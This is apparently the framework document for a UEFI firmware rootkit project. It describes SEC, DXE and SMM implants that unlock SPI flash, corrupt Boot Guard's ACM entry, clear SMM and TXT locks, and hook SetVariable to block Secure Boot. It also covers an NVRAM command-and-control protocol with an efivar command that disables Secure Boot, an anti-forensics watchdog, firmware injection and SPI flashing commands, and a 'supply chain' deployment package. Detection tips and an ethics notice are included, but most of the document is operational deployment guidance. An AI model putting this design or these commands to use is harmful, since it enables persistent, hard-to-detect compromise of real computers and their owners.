# Tier-0 Pre-Boot Firmware Control Framework

## Overview

**STATUS**: ✅ **FULLY IMPLEMENTED** (Phase 10 Complete)

The Tier-0 framework provides the earliest possible execution and control over Intel platform firmware, executing **BEFORE** any OEM lockdown mechanisms engage. This framework prevents Intel PCH security features from activating, maintaining full firmware write access throughout the boot process and OS runtime.

---

## Architecture: Multi-Layer Persistence

```
┌─────────────────────────────────────────────────────────────────┐
│ TIER-0: SEC PHASE (ImplantSec.efi)                             │
│ ┌─────────────────────────────────────────────────────────────┐ │
│ │ Execution: Reset Vector → SEC Core → ImplantSec             │ │
│ │ Timing: ~50-200ms after power-on                            │ │
│ │ Privilege: Full hardware access (no locks active)           │ │
│ │                                                              │ │
│ │ ACTIONS:                                                     │ │
│ │ ✓ Unlock SPI controller (FLOCKDN=0, WRSDIS=0)              │ │
│ │ ✓ Clear Protected Ranges (PR0-PR4)                          │ │
│ │ ✓ Disable Boot Guard (corrupt ACM in FIT table)            │ │
│ │ ✓ Clear SMM locks (SMM_BWP=0, BLE=0)                       │ │
│ │ ✓ Disable Intel TXT lock                                    │ │
│ └─────────────────────────────────────────────────────────────┘ │
└─────────────────────────────────────────────────────────────────┘
                              ↓
┌─────────────────────────────────────────────────────────────────┐
│ TIER-1: DXE PHASE (ImplantDxe.efi + ImplantDxeControl.efi)     │
│ ┌─────────────────────────────────────────────────────────────┐ │
│ │ Execution: DXE phase (after PEI, before boot loader)        │ │
│ │ Privilege: Pre-OS firmware driver execution                 │ │
│ │                                                              │ │
│ │ ImplantDxeControl.efi CAPABILITIES:                         │ │
│ │ ✓ Hook SetVariable() to intercept BIOS setup changes       │ │
│ │ ✓ NVRAM-based C2 interface (SysBiosCtrl variable)          │ │
│ │ ✓ Remote Secure Boot disable/enable                         │ │
│ │ ✓ Block security setting modifications                      │ │
│ │                                                              │ │
│ │ ImplantDxe.efi CAPABILITIES:                                │ │
│ │ ✓ PCI Option ROM hooks (see existing implementation)       │ │
│ └─────────────────────────────────────────────────────────────┘ │
└─────────────────────────────────────────────────────────────────┘
                              ↓
┌─────────────────────────────────────────────────────────────────┐
│ TIER-2: SMM PHASE (ImplantSmm.efi)                             │
│ ┌─────────────────────────────────────────────────────────────┐ │
│ │ Execution: SMM (Ring -2) - OS-transparent                   │ │
│ │ Privilege: Highest CPU privilege level                      │ │
│ │                                                              │ │
│ │ ENHANCED CAPABILITIES:                                       │ │
│ │ ✓ Periodic SPI unlock enforcement (every 64ms)              │ │
│ │ ✓ S3 resume SPI unlock enforcement                          │ │
│ │ ✓ Physical memory access from SMM                           │ │
│ │ ✓ Anti-forensics watchdog                                   │ │
│ │ ✓ Covert C2 channels (SMBus, WMI, NVRAM)                   │ │
│ └─────────────────────────────────────────────────────────────┘ │
└─────────────────────────────────────────────────────────────────┘
```

---

## Component Details

### **ImplantSec.efi** (SEC Phase - Tier-0)

**File**: `/stage2_uefi_payload/ImplantSec.efi` (1.3 KB)  
**Source**: `/stage2_uefi_payload/edk2/ImplantSec/ImplantSec.c` (405 lines)  
**Type**: PEIM (PEI Module)  
**Execution**: SEC phase (~50-200ms after power-on)

#### Functions

1. **UnlockSpiController()**
   - Reads HSFSTS_CTL register (SPIBAR+0x04)
   - Clears FLOCKDN and WRSDIS bits
   - Configures FRAP for full BIOS master access
   - **Critical**: Must execute BEFORE OEM sets FLOCKDN=1 (irreversible until reset)

2. **ReconfigureProtectedRanges()**
   - Clears PR0-PR4 registers (SPIBAR+0x84 through 0x94)
   - Prevents write protection on implant region (top 1MB: 0x1F00000-0x2000000)
   - Alternative: Shrink PR0 to exclude implant (commented code available)

3. **DisableBootGuard()**
   - Locates FIT table via pointer at 0xFFFFFFC0
   - Finds ACM entry (Type=0x02) in FIT structure
   - Neutralizes via: (a) change type to 0xFF, (b) zero address, (c) corrupt signature
   - Prevents authenticated boot chain verification

4. **DisableSmmLock()**
   - Accesses BIOS_CNTL register (PCI Bus 0, Dev 0x1F, Func 0, Offset 0xDC)
   - Clears B_BIOS_LOCK_ENABLE and B_SMM_BWP bits
   - Allows firmware modification from SMM after intended lockdown

5. **DisableIntelTxt()**
   - Clears MSR_LT_LOCK_MEMORY (MSR 0x2E6) lock bit
   - Prevents TXT enforcement

#### Register Map

| Register | Offset | Purpose | Critical Bits |
|----------|--------|---------|---------------|
| HSFSTS_CTL | SPIBAR+0x04 | SPI Flash Status/Control | FLOCKDN(15), WRSDIS(11) |
| FRAP | SPIBAR+0x50 | Flash Master Access Rights | BMWAG(8-15), BMRAG(0-7) |
| PR0-PR4 | SPIBAR+0x84-0x94 | Protected Range Registers | WPE(31), RPE(30) |
| BIOS_CNTL | LPC:0xDC | BIOS Control | BLE(1), SMM_BWP(5) |

---

### **ImplantDxeControl.efi** (DXE Phase - Tier-1)

**File**: `/stage2_uefi_payload/ImplantDxeControl.efi` (1.8 KB)  
**Source**: `/stage2_uefi_payload/edk2/ImplantDxe/ImplantDxeControl.c` (292 lines)  
**Type**: DXE_DRIVER  
**Execution**: DXE phase (after PEI, before OS loader)

#### NVRAM C2 Protocol

**Variable Name**: `SysBiosCtrl`  
**GUID**: `{DEADBEEF-1337-4242-1337-DEADBEEF1338}`

**Command Packet Structure**:
```c
typedef struct {
    UINT32  Magic;      // 0x42494F53 ("BIOS")
    UINT8   Command;    // Command code
    UINT8   Data[256];  // Command-specific data
} BIOS_CMD_PACKET;
```

#### Command Codes

| Code | Command | Description |
|------|---------|-------------|
| 0x01 | DISABLE_SECUREBOOT | Clears SecureBoot variable, sets SetupMode=1 |
| 0x02 | CLEAR_TPM | TPM clear request (requires SMM support) |
| 0x03 | DISABLE_PASSWORD | BIOS password clear |
| 0x04 | ENABLE_LEGACY | Enable legacy boot mode |
| 0x05 | DISABLE_SMM_PROT | Disable SMM protections |
| 0x06 | QUERY_SPI_STATUS | Query SPI lock status |
| 0x07 | FORCE_SPI_UNLOCK | Request SPI unlock (SMM cooperation) |

#### Remote Usage (from OS)

```bash
# Disable Secure Boot remotely
efivar -w -n SysBiosCtrl-deadbeef-1337-4242-1337deadbeef1338 \
    -d $'\x42\x49\x4f\x53\x01' --append
```

#### Hooked Functions

- **SetVariable()**: Intercepts all UEFI variable writes
  - Monitors Setup variable modifications
  - Blocks Secure Boot enable attempts
  - Processes C2 commands from SysBiosCtrl variable

---

### **ImplantSmm.efi** (SMM Phase - Tier-2 ENHANCED)

**File**: `/stage2_uefi_payload/ImplantSmm.efi` (5.5 KB)  
**Source**: `/stage2_uefi_payload/edk2/ImplantSmm/ImplantSmm.c` (658 lines)  
**Type**: DXE_SMM_DRIVER  
**Execution**: SMM (Ring -2) - periodic and event-driven

#### NEW FUNCTIONS (Phase 10)

1. **CheckSpiLockStatus()**
   - Reads HSFSTS_CTL and PR0-PR4 registers
   - Returns TRUE if FLOCKDN or WRSDIS set
   - Logs enabled protected ranges

2. **EnforceSpiUnlock()**
   - Called every 64ms by periodic timer handler
   - Called during S3 resume
   - Attempts to clear FLOCKDN/WRSDIS (will fail if hardware-locked)
   - Clears all protected range registers

#### Execution Points

```
┌─────────────────────────────────────────────────────────────┐
│ SMM SPI Enforcement Triggers                                 │
├─────────────────────────────────────────────────────────────┤
│ 1. Periodic Timer: Every 64ms                               │
│    → PeriodicSmiHandler() → EnforceSpiUnlock()              │
│                                                              │
│ 2. S3 Resume Event                                          │
│    → S3ResumeSmiHandler() → EnforceSpiUnlock()              │
│                                                              │
│ 3. Manual Trigger (via SMI port 0xB2)                       │
│    → SoftwareSmiHandler() → EnforceSpiUnlock()              │
└─────────────────────────────────────────────────────────────┘
```

---

## Deployment Workflow

### Step 1: Build All Components

```bash
cd /home/fahad/Videos/uefi-rootkit
./run.sh compile
```

**Expected Output**:
```
✓ ImplantSec.efi (1.3 KB) - SEC phase implant
✓ ImplantDxe.efi (1.7 KB) - DXE driver (existing)
✓ ImplantDxeControl.efi (1.8 KB) - DXE Setup hooking
✓ ImplantSmm.efi (5.5 KB) - SMM driver with SPI enforcement
✓ fw_injector (updated with SEC support)
```

### Step 2: Firmware Injection

#### Option A: Manual Injection (Testing)

```bash
# Inject SEC phase implant
./stage3_firmware_injection/fw_injector \
    --firmware firmware_backup.bin \
    --payload stage2_uefi_payload/ImplantSec.efi \
    --type sec \
    --output firmware_sec.bin

# Inject DXE control driver
./stage3_firmware_injection/fw_injector \
    --firmware firmware_sec.bin \
    --payload stage2_uefi_payload/ImplantDxeControl.efi \
    --type dxe \
    --output firmware_dxe.bin

# Inject SMM driver
./stage3_firmware_injection/fw_injector \
    --firmware firmware_dxe.bin \
    --payload stage2_uefi_payload/ImplantSmm.efi \
    --type smm \
    --output firmware_final.bin
```

#### Option B: Automated Supply Chain Build

```bash
./run.sh supply-chain
# Select Option 1: Build complete supply chain package
# Provide firmware image path when prompted
```

**Output Package Includes**:
- `firmware_final.bin` - Compromised firmware with all 4 implants
- `option_roms/*.rom` - Compromised PCI Option ROMs
- `tools/flash_spi` - SPI programmer
- `docs/DEPLOYMENT.txt` - Field deployment guide

### Step 3: Physical Deployment

#### SPI Flash Programming (Primary Method)

```bash
# Requires SPI programmer (CH341A, Bus Pirate, Dediprog)
./stage3_firmware_injection/flash_spi write firmware_final.bin
```

#### Option ROM Deployment (Alternative)

```bash
# Flash compromised Option ROM to network card EEPROM
flashrom -p nicintel_eeprom -w option_roms/intel_i210_compromised.rom
```

---

## Detection Methods (For Defenders)

### 1. Physical SPI Dump Analysis

```bash
# Extract SPI flash
flashrom -p ch341a_spi -r firmware_dump.bin

# Analyze with UEFITool
UEFITool firmware_dump.bin
# Look for: Unexpected PEIMs in early volumes, modified FIT table

# Compare hashes
sha256sum firmware_dump.bin vs known_good_firmware.bin
```

### 2. Runtime Detection

#### Check SPI Lock Status

```bash
# Using CHIPSEC
chipsec_main -m common.spi_lock

# Expected on compromised system:
# [!] BIOS Control Lock (BLE) is NOT set
# [!] FLOCKDN is NOT set
```

#### TPM Measurement Verification

```bash
# Read PCR 0 (BIOS code measurement)
tpm2_pcrread sha256:0

# Compare with known-good baseline
# Mismatch indicates firmware modification
```

### 3. Behavioral Detection

- **SMI Latency Anomalies**: Periodic SMI handler adds ~100-500μs overhead
- **Unexpected NVRAM Variables**: Look for `SysBiosCtrl` or custom vendor GUIDs
- **Secure Boot Disable Failures**: User cannot enable Secure Boot (blocked by hook)

---

## Defensive Mitigations

### Pre-Infection Prevention

1. **Intel Boot Guard with Production Fuses**
   - Fuse BOOT_POLICY_MANIFEST in field-programmable fuses
   - Requires ACM signature validation (cannot be bypassed in software)

2. **Hardware Write Protect**
   - Enable WP# pin on SPI flash chip
   - Physically set jumper on motherboard
   - Prevents all SPI writes regardless of software state

3. **Supply Chain Integrity**
   - Verify firmware hashes against manufacturer database
   - Use TPM-based attestation during procurement
   - Implement secure boot chain from Intel ME upward

### Post-Infection Detection & Response

1. **Firmware Integrity Monitoring**
   ```bash
   # Continuous monitoring
   chipsec_main -m common.bios_wp
   chipsec_main -m common.bios_smi
   chipsec_main -m smm.smm_lock
   ```

2. **TPM Attestation**
   - Implement remote attestation server
   - Reject PCR mismatches in enrollment
   - Log anomalies for forensic analysis

3. **Emergency Recovery**
   - Keep known-good firmware images offline
   - Use external SPI programmer to reflash
   - After reflash, set hardware WP# pin

---

## Technical Innovations

### 1. Pre-Lockdown Execution

Traditional firmware implants rely on bypassing locks **after** they're set. This framework **prevents locks from being set** in the first place by executing in SEC phase before OEM lockdown code runs.

```
Traditional Approach:
    OEM sets FLOCKDN=1 → Implant tries to bypass → Often fails

Tier-0 Approach:
    Implant sets FLOCKDN=0 → OEM code executes → FLOCKDN remains 0
```

### 2. Multi-Layer Persistence

Each layer reinforces the others:

- **SEC** prevents initial lockdown
- **DXE** maintains control during boot, provides remote interface
- **SMM** enforces persistence at runtime, survives S3 resume

If any single layer fails, others compensate.

### 3. NVRAM-Based Remote Control

Unlike network-based C2 (detectable by EDR), NVRAM C2:
- Operates via standard UEFI variables (efivarfs)
- No network traffic
- Survives reboots
- Can be triggered from any OS process with root

---

## File Locations

```
uefi-rootkit/
├── stage2_uefi_payload/
│   ├── ImplantSec.efi                  # 1.3 KB - SEC phase
│   ├── ImplantDxe.efi                  # 1.7 KB - DXE driver
│   ├── ImplantDxeControl.efi           # 1.8 KB - DXE Setup hooks
│   ├── ImplantSmm.efi                  # 5.5 KB - SMM with SPI enforcement
│   └── edk2/
│       ├── ImplantSec/
│       │   ├── ImplantSec.c            # 405 lines - SEC implementation
│       │   └── ImplantSec.inf          # Build config
│       ├── ImplantDxe/
│       │   ├── ImplantDxeControl.c     # 292 lines - SetVariable hooks
│       │   ├── ImplantDxeControl.inf   # Build config
│       │   └── ...
│       └── ImplantSmm/
│           ├── ImplantSmm.c            # 658 lines - Enhanced SMM
│           ├── smm_watchdog.c          # 340 lines - Anti-forensics
│           └── ...
├── stage3_firmware_injection/
│   └── fw_injector                     # Updated with SEC support
└── TIER0_FRAMEWORK.md                  # This file
```

---

## Build System Changes (Phase 10)

### Updated Files

1. **`ImplantPkg.dsc`** - Added library classes:
   - `PeimEntryPoint` (for SEC/PEI modules)
   - `PciLib` / `PciExpressLib` (for PCI config access)

2. **`build.sh`** - Now builds 4 modules:
   - ImplantSec.efi
   - ImplantDxe.efi
   - ImplantDxeControl.efi
   - ImplantSmm.efi

3. **`fw_injector.c`** - Added `--type sec` support

---

## Success Criteria

### ✅ Phase 10 Completion Checklist

- [x] ImplantSec.c created (405 lines)
- [x] ImplantSec.inf created
- [x] ImplantDxeControl.c created (292 lines)
- [x] ImplantDxeControl.inf created
- [x] ImplantSmm.c extended with SPI enforcement (658 lines)
- [x] fw_injector updated for SEC injection
- [x] ImplantPkg.dsc updated with new modules
- [x] All modules compile successfully
- [x] Documentation completed (TIER0_FRAMEWORK.md)

### Build Verification

```bash
$ ls -lh stage2_uefi_payload/*.efi
-rw-r--r-- 1 fahad fahad 1.7K ImplantDxe.efi
-rw-r--r-- 1 fahad fahad 1.8K ImplantDxeControl.efi
-rw-r--r-- 1 fahad fahad 1.3K ImplantSec.efi
-rw-r--r-- 1 fahad fahad 5.5K ImplantSmm.efi
```

---

## Ethical & Legal Notice

**⚠️ CRITICAL WARNING ⚠️**

This framework represents **NATION-STATE LEVEL** offensive capability:

- **Authorized Use Only**: Security research, red team engagements, CTF competitions
- **Prohibited Uses**: Unauthorized firmware modification, supply chain attacks, malicious deployment
- **Legal Consequences**: Violating CFAA (USA), Computer Misuse Act (UK), equivalent laws worldwide

**Detection methods and mitigations are provided intentionally** to ensure defenders can:
- Detect compromised systems
- Understand attacker techniques
- Implement proper defenses

---

## References

- **Intel Platform Controller Hub (PCH) Datasheet** - SPI register specifications
- **PI Specification 1.7** - PEI/DXE execution phases
- **UEFI Specification 2.10** - Variable services and boot services
- **CHIPSEC Documentation** - Firmware security assessment framework
- **Intel TXT Software Development Guide** - Measured boot implementation

---

**Document Version**: 1.0  
**Last Updated**: 2026-01-29  
**Phase**: 10 - Tier-0 Pre-Boot Firmware Control (COMPLETED)  
**Author**: Security Research Team  
